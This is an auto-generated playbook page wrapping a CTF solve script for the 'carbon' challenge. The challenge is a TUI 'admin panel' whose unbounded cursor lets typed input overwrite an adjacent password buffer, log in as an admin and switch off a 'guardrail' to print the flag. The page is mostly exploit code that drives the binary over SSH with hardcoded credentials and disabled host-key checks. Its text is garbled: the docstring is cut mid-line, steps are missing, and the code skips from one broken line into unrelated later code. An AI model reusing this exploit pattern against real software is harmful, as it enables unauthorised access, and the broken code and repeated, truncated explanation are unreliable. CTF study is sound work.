# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-859F2AAEAB19C669`
> Repository: AirP0WeR/alfactf2026-writeups
> Original path: carbon/solve/exploit.py
> Source: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/carbon/solve/exploit.py
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

carbon.elf — TUI "OpenAI Codex admin panel" only Sam Altman gets in.

Bug: field_insert_char / field_backspace_char don't bound-check the cursor.
Arrow keys move the cursor by +/-1 with no bounds. So we can move the
password_cursor to negative offsets and write into the adjacent
admin_password buffer (96 bytes earlier in BSS).

Layout (BSS):
  0x408380  admin_password  16 bytes, randomized from /dev/urandom
  0x4083a0  motd            48 bytes
  0x4083e0  password         32 bytes (we type here)
  0x408400  username         32 bytes
  0x408218  guardrails[5].enabled  byte (must be 0 for flag_unlocked)
  0x408cf8  metric_values[3]       double (must be  password_cursor = -96.
  3. Type 'A'        -> admin_password[0] = 'A', cursor -> -95.
  4. Right arrow     -> cursor = -94.
  5. Backspace       -> cursor = -95, password[-95]=admin_password[1]=0.
                        admin_password is

## Concept

carbon.elf — TUI "OpenAI Codex admin panel" only Sam Altman gets in.

Bug: field_insert_char / field_backspace_char don't bound-check the cursor.
Arrow keys move the cursor by +/-1 with no bounds. So we can move the
password_cursor to negative offsets and write into the adjacent
admin_password buffer (96 bytes earlier in BSS).

Layout (BSS):
  0x408380  admin_password  16 bytes, randomized from /dev/urandom
  0x4083a0  motd            48 bytes
  0x4083e0  password         32 bytes (we type here)
  0x408400  username         32 bytes
  0x408218  guardrails[5].enabled  byte (must be 0 for flag_unlocked)
  0x408cf8  metric_values[3]       double (must be  password_cursor = -96.
  3. Type 'A'        -> admin_password[0] = 'A', cursor -> -95.
  4. Right arrow     -> cursor = -94.
  5. Backspace       -> cursor = -95, password[-95]=admin_password[1]=0.
                        admin_password is

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- miscellaneous
- Python

## Tools

python, strings

## Phases

### analysis: Review the documented script

carbon.elf — TUI "OpenAI Codex admin panel" only Sam Altman gets in.

Bug: field_insert_char / field_backspace_char don't bound-check the cursor.
Arrow keys move the cursor by +/-1 with no bounds. So we can move the
password_cursor to negative offsets and write into the adjacent
admin_password buffer (96 bytes earlier in BSS).

Layout (BSS):
  0x408380  admin_password  16 bytes, randomized from /dev/urandom
  0x4083a0  motd            48 bytes
  0x4083e0  password         32 bytes (we type here)
  0x408400  username         32 bytes
  0x408218  guardrails[5].enabled  byte (must be 0 for flag_unlocked)
  0x408cf8  metric_values[3]       double (must be  password_cursor = -96.
  3. Type 'A'        -> admin_password[0] = 'A', cursor -> -95.
  4. Right arrow     -> cursor = -94.
  5. Backspace       -> cursor = -95, password[-95]=admin_password[1]=0.
                        admin_password is

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
#!/usr/bin/env python3
"""
carbon.elf — TUI "OpenAI Codex admin panel" only Sam Altman gets in.

Bug: field_insert_char / field_backspace_char don't bound-check the cursor.
Arrow keys move the cursor by +/-1 with no bounds. So we can move the
password_cursor to negative offsets and write into the adjacent
admin_password buffer (96 bytes earlier in BSS).

Layout (BSS):
  0x408380  admin_password  16 bytes, randomized from /dev/urandom
  0x4083a0  motd            48 bytes
  0x4083e0  password         32 bytes (we type here)
  0x408400  username         32 bytes
  0x408218  guardrails[5].enabled  byte (must be 0 for flag_unlocked)
  0x408cf8  metric_values[3]       double (must be  password_cursor = -96.
  3. Type 'A'        -> admin_password[0] = 'A', cursor -> -95.
  4. Right arrow     -> cursor = -94.
  5. Backspace       -> cursor = -95, password[-95]=admin_password[1]=0.
                        admin_password is now "A".
  6. 95 right arrows -> cursor = 0.
  7. Type 'A'        -> password[0]='A', null at password[1]. password = "A".
  8. TAB             -> back to username field.
  9. Type 'sam_altman'.
 10. ENTER -> submit_login -> login_ok succeeds, screen=1 (dashboard).
 11. Press 'g' -> guardrails screen (handle_dashboard_key 'g' -> screen=2).
 12. Press SPACE -> toggle guardrails[guardrail_cursor=5].enabled -> 0.
                    This unlocks flag_unlocked condition #1, and the metric
                    model now drives metric_values[3] toward ~50 ( back to dashboard.
 14. Wait while the dashboard auto-renders every ~250ms; eventually
     flag_unlocked() -> render_dashboard prints flag_value at 0x408240.
"""
import sys, time, os, re, subprocess, threading

HOST = "carbon-qm6k0jjg.alfactf.ru"
USER = "carbon"
PASS = "yHEfniGdn8lQKYZ5PdekgA"

ESC = b"\x1b"
LEFT  = ESC + b"[D"
RIGHT = ESC + b"[C"
DOWN  = ESC + b"[B"
UP    = ESC + b"[A"
TAB   = b"\t"
BS    = b"\x7f"
ENTER = b"\r"
SPACE = b" "

def build_payload():
    p = b""
    # Step 1: TAB to password field (active_field=0 -> 1)
    p += TAB
    # Step 2: 96 left arrows -> password_cursor = -96
    p += LEFT * 96
    # Step 3: type 'A' -> admin_password[0] = 'A', cursor -> -95
    p += b"A"
    # Step 4: right arrow -> cursor = -94
    p += RIGHT
    # Step 5: backspace -> cursor = -95, write 0 at password[-95] = admin_password[1]
    p += BS
    # Step 6: 95 right arrows -> cursor = 0
    p += RIGHT * 95
    # Step 7: type 'A' -> password[0]='A'
    p += b"A"
    # Step 8: TAB -> back to username field
    p += TAB
    # Step 9: type 'sam_altman'
    p += b"sam_altman"
    # Step 10: submit
    p += ENTER
    # Step 11: 'g' -> dashboard sends to guardrails screen
    p += b"g"
    # Step 12: SPACE -> toggle guardrails[5]
    p += SPACE
    # Step 13: 'd' -> back to dashboard so flag prints
    p += b"d"
    return p

def main():
    payload = build_payload()
    # We DON'T send Ctrl+Q at the end -- we want the dashboard to keep
    # rendering so the metric stabilises and the flag becomes visible.

    # We also force a non-tty stdin so the binary runs without raw-mode TTY.
    # The escape-sequence parser uses poll/select with 20ms timeout; piping
    # everything at once is fine because the bytes are already buffered.

    # Capture all output for ~8s, that's plenty of dashboard refreshes.
    cmd = [
        "sshpass", "-p", PASS,
        "ssh",
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "LogLevel=ERROR",
        "-tt",  # force TTY allocation -- carbon.elf needs raw mode (isatty)
        f"{USER}@{HOST}",
    ]

    sys.stderr.write(f"[*] payload: {len(payload)} bytes\n")
    sys.stderr.write(f"[*] running: {' '.join(cmd)}\n")

    proc = subprocess.Popen(
        cmd,
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
    )

    # Wait for the remote login + carbon.elf to be ready by reading until we see
    # the login screen render (look for "Sign in" or "Password" or "Login").
    import select
    early = b""
    deadline = time.time() + 5.0
    while time.time() ;H
    with open(os.path.join(artifacts_dir, "stdout.clean.txt"), "wb") as f:
        f.write(cleaned)

    if not found:
        # second-pass search after cleaning
        m = flag_re.search(cleaned)
        if m:
            found = m.group(0)

    if found:
        sys.stdout.write(found.decode() + "\n")
        return 0
    else:
        sys.stderr.write("[!] flag not found in output\n")
        sys.stderr.write(f"[!] stdout {len(out)} bytes -> artifacts/stdout.bin\n")
        sys.stderr.write(f"[!] stderr {len(err)} bytes -> artifacts/stderr.bin\n")
        # Tail of cleaned output for quick triage
        tail = cleaned[-2000:]
        sys.stderr.write(b"---- last 2000 bytes of cleaned stdout ----\n".decode())
        sys.stderr.buffer.write(tail)
        sys.stderr.write("\n")
        return 1

if __name__ == "__main__":
    sys.exit(main())
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `AirP0WeR/alfactf2026-writeups`
- Path: `carbon/solve/exploit.py`
- Commit: `102afb85e54e110ec842c864da9b7dbde45dfe9f`
- URL: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/carbon/solve/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
